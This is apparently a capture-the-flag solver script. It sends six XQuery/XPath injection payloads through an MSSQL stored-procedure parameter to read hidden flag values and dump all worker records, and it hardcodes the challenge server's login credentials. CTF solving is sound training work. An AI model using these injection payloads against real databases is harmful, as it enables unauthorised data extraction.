#!/usr/bin/env python3
import os
import subprocess
import tempfile
from pathlib import Path

HOST = "challenges.ringzer0ctf.com"
PORT = "10376"
USER = "worker"
PASSWORD = "NorthSec2023!"
HERE = Path(__file__).resolve().parent


def run_payload(name, payload):
    sql = f"SET NOCOUNT ON;\nUSE god;\nEXEC [dbo].[GetWorkerProperty] @workername = '{payload}';\n"
    with tempfile.NamedTemporaryFile("w", suffix=".sql", delete=False) as f:
        f.write(sql)
        path = f.name
    env = os.environ.copy()
    env["PYTHONPATH"] = str(HERE / "pydeps") + os.pathsep + env.get("PYTHONPATH", "")
    cmd = [
        "python3",
        str(HERE / "pydeps" / "bin" / "mssqlclient.py"),
        f"{USER}:{PASSWORD}@{HOST}",
        "-port",
        PORT,
        "-file",
        path,
    ]
    print(f"\n===== {name} =====")
    print(payload)
    try:
        cp = subprocess.run(cmd, text=True, capture_output=True, timeout=30, env=env)
    finally:
        os.unlink(path)
    print(cp.stdout)
    if cp.stderr:
        print("STDERR:")
        print(cp.stderr)
    print(f"exit={cp.returncode}")


def main():
    payloads = {
        "syntax_probe_sequence": 'x"]/child::node(), <p>ok</p>, //worker[@name="x',
        "flag1_sql_variable_element": 'x"]/child::node(), <flag1>{ sql:variable("@flag") }</flag1>, //worker[@name="x',
        "flag2_sql_column_element": 'x"]/child::node(), <flag2>{ sql:column("w.flag") }</flag2>, //worker[@name="x',
        "both_flags": 'x"]/child::node(), <flags><flag1>{ sql:variable("@flag") }</flag1><flag2>{ sql:column("w.flag") }</flag2></flags>, //worker[@name="x',
        "attribute_all_workers": 'x"] | //worker | //worker[@name="x',
        "descendant_all": 'x"] | //* | //worker[@name="x',
    }
    for name, payload in payloads.items():
        run_payload(name, payload)


if __name__ == "__main__":
    main()
